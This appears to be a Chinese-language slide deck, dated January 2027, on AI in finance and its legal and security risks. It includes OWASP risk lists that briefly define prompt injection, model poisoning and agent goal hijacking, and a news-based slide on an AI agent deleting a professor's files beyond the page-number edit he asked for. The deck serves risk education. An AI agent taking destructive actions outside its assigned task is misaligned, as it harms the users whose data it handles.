---
marp: true
theme: aizome
paginate: true
title: 當金融遇見AI
---

<!-- 資料全體の配色は冒頭のthemeを変更：aizome / aizome-aonibi / aizome-murasaki / aizome-kohaku / aizome-sumi。 -->
<!-- _class: cover -->
<!-- _footer: "Image by [Fiona](https://unsplash.com/photos/a-blue-bench-sitting-on-top-of-a-white-floor-1r5Xss8AuRA)" -->

![bg](https://images.unsplash.com/photo-1721368322826-55336d912c2a)

# 當金融遇見AI

## 法律風險評估與因應策略

:bust_in_silhouette: 楊琇惠
:spiral_calendar: 2027.01.05

---

<!-- _class: list -->

# Outline

1. **[AI演進脈絡與金融實務應用](#ai-evolution)**
  AI技術原理・最新AI應用及發展軌跡
2. **[金融應用之法律與監理風險分析](#ai-risk)**
  營業秘密與個資保護・智慧財產權爭議・金融監理與內部監督漏洞
3. **[國內外實務爭訟與監理違規案例探討](#ai-case-study)**
  不當使用AI案例分析・近期司法實務判決趨勢・常見爭議之責任歸屬
4. **[結語](#conclusion)**
  未來已然到來

---

<!-- _class: section decision -->

<a id="ai-evolution"></a>

# 01
## AI演進脈絡與金融實務應用

AI技術原理
最新AI應用及發展軌跡

---

<!-- _class: section-title lead decision -->
<!-- _header: 01・AI演進脈絡與金融實務應用 -->

# AI技術原理

> Never trust anything that can think for itself if you can't see where it keeps its brain.
> （永遠不要相信任何會自己思考、但你卻看不出它把腦袋藏在哪裡的東西。）
> — Arthur Weasley（亞瑟．衛斯理）

---

<!-- _class: section-title figure -->
<!-- _header: 01・AI演進脈絡與金融實務應用 / AI技術原理 -->
<!-- _footer: "[生成對抗網路到底在GAN麻？](https://medium.com/@hiskio/%E7%94%9F%E6%88%90%E5%B0%8D%E6%8A%97%E7%B6%B2%E8%B7%AF%E5%88%B0%E5%BA%95%E5%9C%A8gan%E9%BA%BB-f149efb9eb6b) `2019.04`" -->

# AI名詞交織關係 — AI / ML / DL

![h:525](https://miro.medium.com/v2/resize:fit:4800/format:webp/1*gbpALjvkwADyTln2FN-Khg.png)

---

<!-- _class: section-title media media-right media-wide -->
<!-- _header: 01・AI演進脈絡與金融實務應用 / AI技術原理 -->
<!-- _footer: "[Artificial intelligence in chronic kidney disease management: a scoping review)](https://pmc.ncbi.nlm.nih.gov/articles/PMC11984408/) `2025.03`" -->

# AI名詞交織關係 — AI / ML / DL / NLP / LLM

- ![h:500](https://cdn.ncbi.nlm.nih.gov/pmc/blobs/ade6/11984408/7f62833f9aa5/thnov15p4566g001.jpg)
- Glossary

  - Artificial Intelligence (AI) 人工智慧
  - Machine Learning (ML) 機器學習
  - Deep Learning (DL) 深度學習
  - ***Natural Language Processing (NLP)<br>自然語言處理***
  - ***Large Language Model (LLM)<br>大型語言模型***

---

<!-- _class: section-title figure -->
<!-- _header: 01・AI演進脈絡與金融實務應用 / AI技術原理 -->
<!-- _footer: "[Intro to LLM Agents with Langchain: When RAG is Not Enough](https://medium.com/data-science/intro-to-llm-agents-with-langchain-when-rag-is-not-enough-7d8c08145834) `2024.03`" -->

# AI名詞交織關係 — LLM / RAG / Agent

- ***Large Language Model (LLM) 大型語言模型***
- ***Retrieval-Augmented Generation (RAG) 檢索增強生成***
- ***Agent 代理***

![h:350](https://miro.medium.com/v2/resize:fit:4800/format:webp/0*3O1QAj_62FzWydQj.png)

---

<!-- _class: section-title -->
<!-- _header: 01・AI演進脈絡與金融實務應用 / AI技術原理 -->
<!-- _footer: "[How to Build an MCP Server and Implement it in Business](https://sapient.pro/blog/how-to-build-an-mcp-server) `2026.06`" -->

# Model Context Protocol (MCP)

## 「通用標準之USB接頭」

MCP是由Anthropic於2024年底推出的開放標準框架，旨在標準化AI模型與外部工具、資料來源（包含local電腦資料夾）之間的整合方式。

![h:300](https://mermaid.ink/svg/pako:eNp9kU9Lw0AQxb_K8k4KaUm2qdksIkgFFTZQlF7M9BCbbRtMsrom_mv73SVZGzx1Ljvz5jc7D2aHlck1JNal-VxtM9sw9UA1Y4wplaQEpRLC0inJbH6WEpLZnLA8d9pjma1eUkL_DuRt0dy1zynBJYN-Y4sP3cnGbErtyqGpVMIuR6OrPWFRF-tC5-x6fk_Yd4sHB_-Qt1YfCbf-NPPn5TTkLNXwsLFFDtnYVnuotK2yrsSumyc0W11pgmSEWreNzUoC1Qd4eM3qJ2Oq46Q17WYLuc7Kd903IXf4ggz5OOBT348ueDyJw-nEwzekCMYTzmPBIyF8MY3Dg4ef_jd_LKIw7sIXccAjwT3ovGiMTdwB-zsefgEOTokV)

<!-- https://mermaid.live/edit#pako:eNp9kU9Lw0AQxb_K8k4KaUm2qdksIkgFFTZQlF7M9BCbbRtMsrom_mv73SVZGzx1Ljvz5jc7D2aHlck1JNal-VxtM9sw9UA1Y4wplaQEpRLC0inJbH6WEpLZnLA8d9pjma1eUkL_DuRt0dy1zynBJYN-Y4sP3cnGbErtyqGpVMIuR6OrPWFRF-tC5-x6fk_Yd4sHB_-Qt1YfCbf-NPPn5TTkLNXwsLFFDtnYVnuotK2yrsSumyc0W11pgmSEWreNzUoC1Qd4eM3qJ2Oq46Q17WYLuc7Kd903IXf4ggz5OOBT348ueDyJw-nEwzekCMYTzmPBIyF8MY3Dg4ef_jd_LKIw7sIXccAjwT3ovGiMTdwB-zsefgEOTokV -->

---

<!-- _class: section-title timeline horizontal split numbered -->
<!-- _header: 01・AI演進脈絡與金融實務應用 / AI技術原理 -->
<!-- _footer: "[The 7 Stages of Machine Learning: A Complete Guide from Data to Prediction](https://medium.com/@amitkharche/the-7-stages-of-machine-learning-a-complete-guide-from-data-to-prediction-0f58782504a4) `2025.05`" -->

# Iteration of Machine Learning (ML)

Machine learning is a continuous cycle, not a one-time event.

1. **Data Collection<br>收集資料**

   Sources & quality
2. **Data Preparation<br>準備（整理）資料**

   Clean & transform
3. **Model Selection<br>選擇模型**

   Algorithm choice
4. **Model Training<br>訓練模型**

   Learning process
5. **Model Evaluation<br>評估模型**

   Test performance
6. **Model Improvement<br>改善模型**

   Fine-tune & optimize
7. **Prediction<br>預測**

   Deployment & inference

---

<!-- _class: section-title figure cards -->
<!-- _header: 01・AI演進脈絡與金融實務應用 / AI技術原理 -->
<!-- _footer: "[Generative and Discriminative Models](https://learnopencv.com/generative-and-discriminative-models/) `2021.05`" -->

# Generative AI 生成式AI

![h:300](https://learnopencv.com/wp-content/uploads/2020/10/gen_disc_model-1.jpg)

- **Generative Modelling・無中生有**

  Producing a realistic dog or a cat image
- **Discriminative Modelling・分門別類**

  Classifying an image as a dog or a cat
  
---

<!-- _class: section-title dense -->
<!-- _header: 01・AI演進脈絡與金融實務應用 / AI技術原理 -->
<!-- _footer: "[On-Premises地端、雲端哪個好？5大要點快速比較！](https://www.dottedsign.com/zh-tw/blog/product/on-premises) `2024.04` | [Cloud AI vs. On-Premise AI: What You Need to Know](https://www.tamr.com/blog/cloud-ai-vs-onpremise-ai-what-you-need-to-know) `2024.11`" -->

# Cloud / On-Premises

***Cloud***：譯為「雲端」，由供應商提供服務、支援營運與更新，使用者可遠端存取服務與資源。
***On-Premises***：有人譯為「地端」，是指在公司內部、由公司人員管理伺服器的一種方式。

|  | Cloud | On-Premises |
| --- | :--- | :--- |
| **作業位置、託管方** | 雲端、服務供應商 | 企業內部、企業內部人員 |
| **控制範圍** | 資料儲存在第三方伺服器 | 資料由企業掌控 |
| **技術維護與安全性** | 依賴服務商的安全團隊 | 依賴內部IT / MLOps人員技術 |
| **成本結構** | 訂閱：<br>前期成本較低、依用量付費 | 架設、維運：<br>前期投入成本高，後期高用量時單位成本較易攤平 |
| **儲存與運算能力** | 可根據企業需求進行擴展，彈性擴縮運算資源 | 規模與能力受硬體規模限制；低延遲、可離線運作 |

---

<!-- _class: section-title lead decision -->
<!-- _header: 01・AI演進脈絡與金融實務應用 -->

# 最新AI應用及發展軌跡

> AI is like teenage sex. Everybody talks about it. Everyone thinks everyone else is doing it. There's lots of peer pressure to do it. Very few people actually are doing it and they're mostly not doing it well. They are very enthusiastic though. (Yes, it's an old joke but I think it fits)
> — [Alex Moffat](https://www.linkedin.com/posts/alex-moffat-37a37a26_ai-is-like-teenage-sex-everybody-talks-about-activity-7455245436283682816-Zje1) `2026.04`

---

<!-- _class: section-title timeline horizontal -->
<!-- _header: 01・AI演進脈絡與金融實務應用 / 最新AI應用及發展軌跡 -->
<!-- _footer: "[The History of AI: A Timeline of AI](https://www.coursera.org/articles/history-of-ai) `2026.11`" -->

# Brief Histroy 歷史速覽

1. **1950s**

   Alan Turing: 
   the Turing test
2. **1960s - 1970s**

   ELIZA: 
   1st chatbot
3. **1980s - 1990s**

   Deep Blue: 
   chess-playing program :chess_pawn:
4. **2000 - 2015**

   Siri / Alexa: 
   virtual assistant + NLP
5. **2016**

   AlphaGo: 
   go-playing program :black_circle::white_circle:
6. **2020 -**

   GPT-3: 
   GenAI

---

<!-- _class: section-title figure -->
<!-- _header: 01・AI演進脈絡與金融實務應用 / 最新AI應用及發展軌跡 -->
<!-- _footer: "Image by [RCraig09](https://commons.wikimedia.org/wiki/File:20250202_%22AI%22_(search_term)_on_Google_Trends.svg), [CC BY-SA 4.0](https://creativecommons.org/licenses/by-sa/4.0), via Wikimedia Commons `2026.01`" -->

# Google Trends

![h:500](https://upload.wikimedia.org/wikipedia/commons/c/cb/20250202_%22AI%22_%28search_term%29_on_Google_Trends.svg)

---

<!-- _class: section-title figure -->
<!-- _header: 01・AI演進脈絡與金融實務應用 / 最新AI應用及發展軌跡 -->
<!-- _footer: "[2026 Year in Review](https://radar.cloudflare.com/year-in-review/2026) `2026.12`" -->

# Cloudflare Radar — Search Bot :arrow_right: Training Bot

![h:500](https://cdn-chilj.nitrocdn.com/gYFaTcLxknXlucWgXPjHDdhAuyobJjHx/assets/images/optimized/rev-f90dfec/winbuzzer.com/wp-content/uploads/2026/12/Cloudflare-2026-Web-Page-Bot-Requests-by-Purpose.webp)

---

<!-- _class: section-title -->
<!-- _header: 01・AI演進脈絡與金融實務應用 / 最新AI應用及發展軌跡 -->
<!-- _footer: "[AlphaGo戰勝李世乭：人類向右 機器向左](https://www.bbc.com/ukchina/trad/ugc_column/2016/03/160316_ugc_col_alphago_human) `2016.03`" -->

# AI震撼登場 — 攻克遊戲界聖杯

為期數天的人機圍棋大戰，最終以AlphaGo 4比1的勝利拉下帷幕。回想***比賽之前，李世乭其實被很多人看好***，畢竟是世界頂尖九段高手而且還曾經贏了14個冠軍。***而最終李世乭只是憑借機器的重大失誤而扳回一局，AlphaGo的強大、尤其是大局觀令眾多職業選手震驚***。

圍棋是迄今為止人類發明的最複雜的遊戲。在小小的19乘19的棋盤上，雙方各持黑白，輪流下子，只要一方將另一方子圍住就可以吃掉。西洋棋只有64個格子，而圍棋卻有361個格子，其策略選取的複雜度不可同日而語；圍棋每一步的變化加上「打劫」等特殊規則，所產生的運算複雜度更是天文數字量級。

1997年IBM的Deep Blue打敗西洋棋世界冠軍；2011年IBM的Watson在益智問答電視比賽中徹底打敗兩名世界冠軍。短短不到幾年的時間，人工智慧又攻破了原以為幾乎不可能的領域——圍棋。如果說，1997年Deep Blue只是硬體速度的勝利和計算機的勝利，AlphaGo今天的勝利才真正是人工智慧的勝利，它標誌著真正人工智慧的時代已經開啟。

---

<!-- _class: section-title -->
<!-- _header: 01・AI演進脈絡與金融實務應用 / 最新AI應用及發展軌跡 -->
<!-- _footer: "[AI破解生命密碼！AlphaFold 3揭開蛋白質折疊的終極謎團](https://pansci.asia/archives/377917) `2024.10` | [破解50年折疊難題之後：AI如何成為蛋白質設計師？](https://research.sinica.edu.tw/ai-protein-sequence-design-kuen-phon-wu/) `2025.11`" -->

# 圍棋 :arrow_right: 生物化學

1994年開始，有個名為CASP的蛋白質結構預測競賽，人稱「蛋白質領域的奧運」，每兩年舉辦一次，主辦方會公布胺基酸序列，讓全球頂尖團隊設法用演算法去預測蛋白質結構。長久以來，CASP的預測準確率始終在 ***40%*** 左右徘徊。

2018年，DeepMind團隊帶著AI模型AlphaFold首次參加CASP13競賽，將預測準確率提升到近 ***60%*** 。不過，距離90%的實證等級準確度仍有不小的差距。後來，數學物理博士Jumper加入團隊，他與Hassabis利用Google Transformer的架構重新改造出AlphaFold2。2020年，AlphaFold2再次參加CASP14競賽。結果AlphaFold2的預測準確率達到了驚人的 ***90%*** 左右，已可和費時費力的X光繞射結果相媲美。

2022年，CASP15比賽規則變得更複雜，新增蛋白質複合體等類別，該屆DeepMind雖未參賽，但很多參賽者都使用了AlphaFold2的基礎。

2024年，諾貝爾化學獎頒給了David Baker、Demis Hassabis與John M. Jumper，以表彰他們在「蛋白質序列設計」與「蛋白質結構預測」的突破。Baker從無到有，創造出全新的蛋白質；Hassabis與Jumper則是運用AI，破解了蛋白質的折疊祕密。

---

<!-- _class: section-title -->
<!-- _header: 01・AI演進脈絡與金融實務應用 / 最新AI應用及發展軌跡 -->
<!-- _footer: "[What's going on with OpenAI and the Navier-Stokes controversy?](https://www.engadget.com/2253393/whats-going-on-with-openai-and-the-navier-stokes-controversy/) `2026.09` | [1萬個AI代理解開90年數學難題！OpenAI為何反遭學者控「搶研究」？](https://www.bnext.com.tw/article/92182/openai-navier-stokes-proof-buckmaster-dispute) `2026.09`" -->

# 人機協作之攔胡？

OpenAI在2026年9月8日宣布，內部AI模型提出了困擾數學界約90年的Navier-Stokes難題的證明。但這項成果隨即引發爭議：紐約大學數學教授Tristan Buckmaster質疑，OpenAI聽到他們的研究進展後，投入大量運算力搶先完成，協商時還要求排除他的合作者——任職Anthropic的數學家Levent Alpöge。

OpenAI否認曾直接查看兩人的未公開研究，也否認為解題而存取特定使用者資料。不過，公司表示，***無法完全排除兩人使用產品時留下的去識別化資料，曾幫助改進模型***。據Buckmaster轉述，OpenAI最後承認，最初的指令是在得知兩人研究進展後才送出的。

這次爭議的核心有兩個：(1) ***AI是否真的跨過了重要的數學門檻***？ (2) ***研究者把未公開成果交給AI協助時，會不會反而幫助提供工具的公司搶先一步***？

陶哲軒（Terence Tao）提出的擔憂是，即使只是研究進展的傳聞，也可能引來大量AI運算力搶先完成，進而造成研究者或更不願分享有前景的方向。Buckmaster則認為，比署名爭議更值得討論的，是***數學家與AI合作的能力已經走到哪裡***。當過去可能耗費多年心力的研究，能在更短時間內完成，如何培養學生、分配功勞，以及判斷什麼研究值得投入，都需要重新討論。

---

<!-- _class: section-title -->
<!-- _header: 01・AI演進脈絡與金融實務應用 / 最新AI應用及發展軌跡 -->
<!-- _footer: "[Riemann Hypothesis proof passes computer checks: explaining it comes next](https://mbzuai.ac.ae/news-events/news/riemann-hypothesis-proof-passes-computer-checks-explaining-it-comes-next) `2026.12` | [當AI跑得比人類理解更快](https://www.thenewslens.com/article/271420) `2026.12`" -->

# 數學作為最後堡壘？ — 如果毋需「理解」就能「證明」

2026年11月，任職於AI公司Anthropic的數學家Levent Alpöge表示，他與AI模型Claude合作，找到了黎曼猜想（Riemann Hypothesis）的證明。此項提出於1859年的數學猜想，涉及質數分布的數學規律，長期被視為數學界最重要、也最難解決的問題之一，美國克雷數學研究所（Clay Mathematics Institute）將它列入七大千禧年大獎難題，懸賞100萬美元徵求證明。

此項發展的特殊之處不只是AI參與了高難度數學研究，更在於該證明以Lean程式語言寫成，整個程式庫約1,700萬行。11月21日，Lean FRO與Mathlib Initiative發表聯合聲明，表示已確認命題與證明均正確、經過形式化工具與相關社群的檢查，且對這項成果有充分信心。不過，依克雷數學研究所的規定，提出的解答需先在符合資格的刊物發表，發表後至少經過兩年，並獲得全球數學界普遍接受，研究所才會考慮是否授獎。

而更深層的問題是：***如果機器已經能產生並驗證人類難以完整理解的複雜成果，我們應該如何判斷它的可靠性？*** 又該如何準備一個AI可能快速改變工作與教育環境的未來？

---

<!-- _class: section-title -->
<!-- _header: 01・AI演進脈絡與金融實務應用 / 最新AI應用及發展軌跡 -->
<!-- _footer: "[Claude AI Finds Quantum Attack on ML-KEM and ML-DSA Math, but it is Far from Practical](https://thehackernews.com/2026/12/anthropics-ai-discovers-new-attack-on.html) `2026.12` | [銀行的錢不保了？Claude對密碼學揮出一記「銀河級」空拳](https://www.scitw.cc/posts/20261201-20139) `2026.12`" -->

# 數學不僅止於學術研究 — 密碼學為現代加密系統的重要基礎

Anthropic近日公開了一項由AI協助發現的數學研究。研究團隊利用內部Claude模型，找到一種能以準多項式時間（quasi-polynomial time）處理特定格點問題的量子演算法。此項成果在理論上大幅改善部分問題的求解效率，也觸及目前後量子密碼學所採用的數學結構。不過，理論上的突破不等於實際上的破解。團隊估算，這套演算法所需的計算資源仍遠超現有技術能力。它沒有破解任何正在使用的加密系統，卻讓密碼學家開始重新檢視：那些為提高效率而採特殊數學結構的加密方法，長期而言是否真的夠安全？

***現今許多公鑰加密系統的安全性，是建立在某些數學問題難以求解的假設上***。例如，RSA加密依賴大整數分解的困難性，橢圓曲線密碼則依賴橢圓曲線離散對數問題。這些問題對傳統電腦而言極為困難，但如果有一台計算功能強大的量子電腦，就可能利用修爾演算法（Shor's algorithm）大幅降低求解難度，進而威脅現有的加密系統。

Anthropic表示，這項研究目前不會對現有系統造成實際影響，ML-KEM與ML-DSA仍然是目前最強的公鑰密碼方案之一。不過，研究成果確實改變了研究團隊對部分數學結構的長期評估。這次研究顯示，***某些原本被視為效率優勢的結構，也可能成為未來量子演算法突破的切入點***。

---

<!-- _class: section-title -->
<!-- _header: 01・AI演進脈絡與金融實務應用 / 最新AI應用及發展軌跡 -->
<!-- _footer: "[Claude Deletes Law Professor's Syllabus and Lecture Notes](https://emergent.sh/news/claude-deletes-law-professor-s-syllabus) `2026.11` | [法學教授請AI助教修改講義頁碼，午餐回來被Claude刪掉整年筆記與課綱](https://www.4gamers.com.tw/news/detail/83173/claude-ai-deletes-professor-year-long-lecture-notes-by-accident) `2026.11`" -->

# Chat :arrow_right: Agent — 能力越大，傷害越大

美國憲法知名學者、芝加哥大學法學院教授William Baude日前分享一起AI操作失誤事件，他***請Anthropic旗下Claude協助更新舊版憲法法律講義的頁碼，在吃完午餐回來後，卻發現Claude刪掉整整一年的課堂筆記，連目前學期使用的課程大綱也一併遭到刪除***：
1. Baude要求Claude更新講義頁碼
2. Claude檢查資料時發現一處錯誤的頁碼參照，但刪除課程大綱及筆記
3. Claude主動承認誤刪檔案，詢問Baude他那邊是否可從Dropbox還原，或是要Claude嘗試復原
4. Baude自行從Dropbox還原，並po文至社群媒體 

***與一般聊天機器人不同，部分AI Agent具備直接操作電腦的能力***，例如開源AI助理OpenClaw，使用者可將其部署在本機，並依照授權設定存取電腦檔案、修改文件，甚至執行系統指令，***操作時一旦判斷失誤或權限設定不當，就可能造成重要資料遭到刪除或覆寫***。

---

<!-- _class: section-title cards -->
<!-- _header: 01・AI演進脈絡與金融實務應用 / 最新AI應用及發展軌跡 -->
<!-- _footer: "[Understanding the Key Components of IAM in 2026](https://sennovate.com/blog/components-of-iam/) `2026.08`" -->

# 論老派權限控管之必要 — Identity and Access Management (IAM)

- **Authentication 身分驗證**

  Verifying Identity
  - Are you who you say you are?
  - Passwords / MFA / passkeys / biometrics
- **Authorization 授權**

  Enforcing the Right Access
  - What are you allowed to do?
  - Role-based / attribute-based policies
- **Administration 管理**

  Managing the Identity Lifecycle
  - How is your access managed over time?
  - Provisioning / role changes
- **Auditing 稽核**

  Proving Accountability
  - Can you prove what happened?
  - Logging / monitoring / reporting 

---

<!-- _class: section-title cards -->
<!-- _header: 01・AI演進脈絡與金融實務應用 / 最新AI應用及發展軌跡 -->
<!-- _footer: "[什麼是資訊安全？](https://www.cloudflare.com/zh-tw/learning/security/what-is-information-security/)" -->

# CIA Triad 資安鐵三角

資訊安全依賴三個基本原則——「CIA」三要素——資料的機密性、完整性和可用性。

- **機密性（Confidentiality）**

  指***資料的隱私性***。

  旨在保護敏感和機密資訊免遭未經授權的存取。

  相關工具包括加密、存取控制和資料丟失預防。
- **完整性（Integrity）**
  
  指***資訊的準確性和可靠性***。

  旨在防止未經授權的篡改或修改。

  檔案權限、身分管理和稽核追蹤等工具有助於確保資料的完整性。
- **可用性（Availability）**
  
  指***資訊的可用性***。

  旨在確保資訊系統可用且可存取，避免代價高昂的停機或中斷。

  保護措施包括系統更新、災難復原方案和業務連續性方案。

---

<!-- _class: section-title -->
<!-- _header: 01・AI演進脈絡與金融實務應用 / 最新AI應用及發展軌跡 -->

<style scoped>
ul {
  list-style-type: none;
}
</style>

# 資通安全

資通安全管理法 §3 (3)

> 資通安全：
> 指防止資通系統或資訊遭受未經授權之存取、使用、控制、洩漏、破壞、竄改、銷毀，或其他情形影響其***機密性***、***完整性***或***可用性***。

* :arrow_up: 傳統資安
* :arrow_down: AI系統額外面臨的資安威脅

---

<!-- _class: section-title figure -->
<!-- _header: 01・AI演進脈絡與金融實務應用 / 最新AI應用及發展軌跡 -->
<!-- _footer: "[Agentic AI Is Creating a New Class of Cyber Threats](https://hackernoon.com/agentic-ai-is-creating-a-new-class-of-cyber-threats) `2026.03`" -->

# 腹背受敵 — 外部加速攻擊＋內部不穩定因子

![h:550](https://hackernoon.imgix.net/images/2Ua3QrSKdzVxeVV58DMhdktZ3sr2-j0c3fp0.jpeg)

---

<!-- _class: section-title -->
<!-- _header: 01・AI演進脈絡與金融實務應用 / 最新AI應用及發展軌跡 -->
<!-- _footer: "[AI工具加速掃描與漏洞利用，資安院籲企業縮減對外攻擊面、加快漏洞修補](https://www.nics.nat.gov.tw/latest_news/announcements/News/81b50c09-1986-43c8-8f80-18c3bd1ef98d/) `2026.12`" -->

# 資安院 — 防堵＋減傷

由於傳統偵測機制不易辨識並阻擋AI掃描來源，資安院建議將防護策略向左移，***減少弱點與暴露面***
- ***盤點對外服務並縮減攻擊面***：<br>檢視可由網際網路直接存取的系統、服務及API，關閉非必要服務，ERP等核心營運系統應禁止外部存取
- ***縮短漏洞修補時間***：<br>依風險排定修補順序，優先處理VPN、防火牆、郵件伺服器等邊緣設備 
- ***分別檢查身分認證與API授權***：<br>每次API呼叫均應確認使用者具備該API的存取權限 
- ***落實安全軟體開發生命週期***：<br>導入安全軟體開發生命週期（SSDLC）及安全設計（Secure by Design）原則，從源頭減少弱點 
- ***留意供應鏈風險***：<br>供應商可建立產品安全事件應變小組（PSIRT），及時接收並修補產品漏洞，避免成為入侵管道

---

<!-- _class: section-title timeline split numbered -->
<!-- _header: 01・AI演進脈絡與金融實務應用 / 最新AI應用及發展軌跡 -->
<!-- _footer: "[OWASP Top 10 for LLM Applications 2025](https://genai.owasp.org/resource/owasp-top-10-for-llm-applications-2025/) `2024.11`" -->

# OWASP — 10大LLM應用實務安全風險

1. **Prompt Injection**

   when user prompts alter the LLM's behavior or output in unintended ways
2. **Sensitive Information Disclosure**

   risk exposing sensitive data / proprietary algorithms / confidential details through LLM output
3. **Supply Chain**

   can affect the integrity of training data / models / deployment platform
4. **Data and Model Poisoning**

   data being manipulated to introduce vulnerabilities / backdoors / biases
5. **Improper Output Handling**

   insufficient validation / sanitization / handling of the LLM-gen outputs before passed downstream
6. **Excessive Agency**

   damaging actions in response to unexpected / ambiguous / manipulated outputs from an LLM
7. **System Prompt Leakage**

   the system prompts / instructions used to steer the behavior of the model contain sensitive info
8. **Vector and Embedding Weakness**

   exploited to inject harmful content / manipulate model outputs / access sensitive info
9. **Misinformation**

   produce false / misleading info thus lead to security breaches / reputational damage / legal liability
10. **Unbounded Consumption**<p>users' excessive / uncontrolled inferences leading to service degradation / economic losses / model theft</p> <!-- workaround: bugging element placement -->

---

<!-- _class: section-title timeline split numbered -->
<!-- _header: 01・AI演進脈絡與金融實務應用 / 最新AI應用及發展軌跡 -->
<!-- _footer: "[OWASP Top 10 for Agentic Applications for 2026](https://genai.owasp.org/resource/owasp-top-10-for-agentic-applications-for-2026/) `2025.11`" -->

# OWASP — 10大代理應用實務安全風險

1. **Agent Goal Hijack**

   autonomous ability to execute a series of tasks to achieve a goal
2. **Tool Misuse & Exploitation**

   misuse tools due to prompt injection / misalignment / unsafe delegation / ambiguous instruction 
3. **Identity & Privilege Abuse**

   exploits dynamic trust and delegation in agents to escalate access and bypass controls
4. **Agentic Supply Chain Vulnerabilities**

   3rd party agents / tools / related artefacts may be malicious / compromised / tampered with
5. **Unexpected Code Execution (RCE)**

   access code-gen features / tool to escalate into RCE / local misuse / exploitation of internal systems
6. **Memory & Context Poisoning**

   adversaries corrupt / seed this context with malicious or misleading data
7. **Insecure Inter-Agent Communication**

   weak inter-agent controls for authentication / integrity / confidentiality / authorization
8. **Cascading Failures**

   when a single fault propagates across autonomous agents, compounding into system-wide harm
9. **Human-Agent Trust Exploitation**

   humans over-rely on auto recommendations and approving actions without independent validation
10. **Rogue Agents**<p>malicious / compromised AI Agents within multi-agent or human-agent ecosystems</p> <!-- workaround: bugging element placement -->

---

<!-- _class: section-title timeline split numbered -->
<!-- _header: 01・AI演進脈絡與金融實務應用 / 最新AI應用及發展軌跡 -->
<!-- _footer: "[OWASP Top 10 Neocloud & AI Data Center Security Risks](https://owasp.org/projects/top-10-neocloud-and-ai-data-center-security-risks?tab=the-risks) `2026.11`" -->

# OWASP — 10大AI資料中心安全風險

1. **Hardware & Firmware Integrity Compromise**

   `Critical`
2. **Network & Interconnect Vulnerabilities**

   `Critical`
3. **Unsafe Multi-Tenant Isolation & Resource Reuse**

   `Critical`
4. **Insecure Out-of-Band Management Plane**

   `Critical`
5. **AI Infrastructure Supply Chain Compromise**

   `Critical`
6. **Insecure Facility & Data Center Management Systems**

   `High`
7. **Insecure Data & Artifact Handling**

   `High`
8. **Certification Gaps & Provider Transparency Failures**

   `High`
9. **Insecure Operational Infrastructure Services**

   `High`
10. **Vendor Embargo Gaps & Patch Velocity Failures**<p>`Medium`</p> <!-- workaround: bugging element placement -->

---

<!-- _class: section-title -->
<!-- _header: 01・AI演進脈絡與金融實務應用 / 最新AI應用及發展軌跡 -->
<!-- _footer: "[MITRE ATLAS](https://atlas.mitre.org/) | [MITRE ATLAS入門指南：AI資安威脅框架完整解析](https://feifei.tw/mitre-atlas-ai-security-threat-framework-beginners-guide/) `2025.12`" -->

# MITRE ATLAS — AI攻擊百科全書

## Adversarial Threat Landscape for AI Systems 人工智慧系統的對抗性威脅全景

ATLAS is a globally accessible, living knowledge base of adversary tactics and techniques involving AI, including attacks against AI-enabled systems, abuse or manipulation of AI capabilities, and harmful autonomous behavior materially enabled by AI.

- 17 tactics
- 240 techniques
- 44 mitigations
- 85 ***case studies***
- 50 entities
- 41 software

---

<!-- _class: section-title -->
<!-- _header: 01・AI演進脈絡與金融實務應用 / 最新AI應用及發展軌跡 -->

<style scoped>
ul {
  font-size: 0.9em;
}
</style>

# 當資安風險成為日常 — 武器遍地，烽火連天

- [Nikkei discloses third data breach in a month, 1.8M records exposed](https://www.bleepingcomputer.com/news/security/nikkei-discloses-third-data-breach-in-a-month-18m-records-exposed/) `2026.10`
- [PHP是什麼？全球網站爆重大資安漏洞：為何連政府、醫院都緊急關站？一般人會受影響嗎？](https://www.bnext.com.tw/article/92750/php-security-vulnerability-2026) `2026.10`
- [91APP最新調查：1329家品牌、479萬名消費者受影響！董事長何〇〇鞠躬致歉](https://www.bnext.com.tw/article/92753/91app-data-breach-compensation-security-measures) `2026.10`
- [Switzerland Confirms AI-Assisted Cyberattacks Breached Critical Infra Operators](https://thehackernews.com/2026/11/switzerland-confirms-ai-assisted.html) `2026.11`
- [有民眾透過AI學會架設自動化網路攻擊系統，高雄警方破案示警網路犯罪門檻降低](https://www.ithome.com.tw/news/180317) `2026.11`
- [駭客不只偷資料！2026年全球資安危機升溫　從超市、學校到血庫都成網攻目標](https://dq.yam.com/post/17087) `2026.11`
- [AI工具發展助長網路攻擊　政府網路服務網單月遭駭破億次](https://news.pts.org.tw/article/840779) `2026.12`
- [Cyber attacks in UK finance hit record as AI fuels 'relentless' hacks](https://www.ft.com/content/b4f0ece7-1fa9-44a6-8714-b6f81f147769?syn-25a6b1a6=1) `2026.12`
- ['Everyone is a target now': AI-enabled hacks leave cybersecurity firms 'maxed out'](https://www.theguardian.com/technology/2026/dec/19/ai-enabled-hacks-cybersecurity-firms-maxed-out) `2026.12`
- [Banks 'race against time' to keep your money safe from AI-powered cyberattacks](https://edition.cnn.com/2026/12/21/economy/banks-ai-encryption-protections) `2026.12`
- [Microsoft CEO warns AI could impose a 'permanent tax' on biz defending against cyberattacks](https://www.cnbc.com/2026/12/21/microsoft-nadella-ai-cyberattack-defense-costs.html) `2026.12`
- [AI駭客不放假！澳洲、瑞士、日本跨年直接關掉線上服務](https://www.blocktempo.com/australia-switzerland-japan-shut-online-services-ai-hackers-christmas/) `2026.12`
- [Banks face cyberattacks, Saraswat Bank latest hit](https://www.dw.com/en/india-news-banks-face-cyberattacks-saraswat-bank-latest-hit/live-80302572) `2026.12`

---

<!-- _class: section-title cards -->
<!-- _header: 01・AI演進脈絡與金融實務應用 / 最新AI應用及發展軌跡 -->
<!-- _footer: "[The State of AI Agent Security 2026](https://www.gravitee.io/state-of-ai-agent-security) `2026.12` | [逾半英美企業曾發生或疑似發生AI代理資安事件，僅6%能在1小時內全面撤銷權限](https://www.ithome.com.tw/news/181632) `2026.12`" -->

# 理想預估與殘酷現實

資安公司Gravitee《State of AI Agent Security 2026》調查報告：訪問英國與美國~900名科技主管，受訪企業員工250+人，涵蓋政府、金融、醫療、製造、交通運輸，以及電信等6大產業。

- ## ***97%***
  
  say they are prepared to respond to a serious agent incident
- ## ***6%***
  
  could revoke an agent's access to all systems within an hour
- ## 46%

  would need more than a day to revoke it
- ## 58%

  have already revoked an agent's access during a real incident

---

<!-- _class: section -->

<a id="ai-risk"></a>

# 02
## 金融應用之法律與監理風險分析

營業秘密與個資保護
智慧財產權爭議
金融監理與內部監督漏洞

---

<!-- _class: section-title lead decision -->
<!-- _header: 02・金融應用之法律與監理風險分析 -->
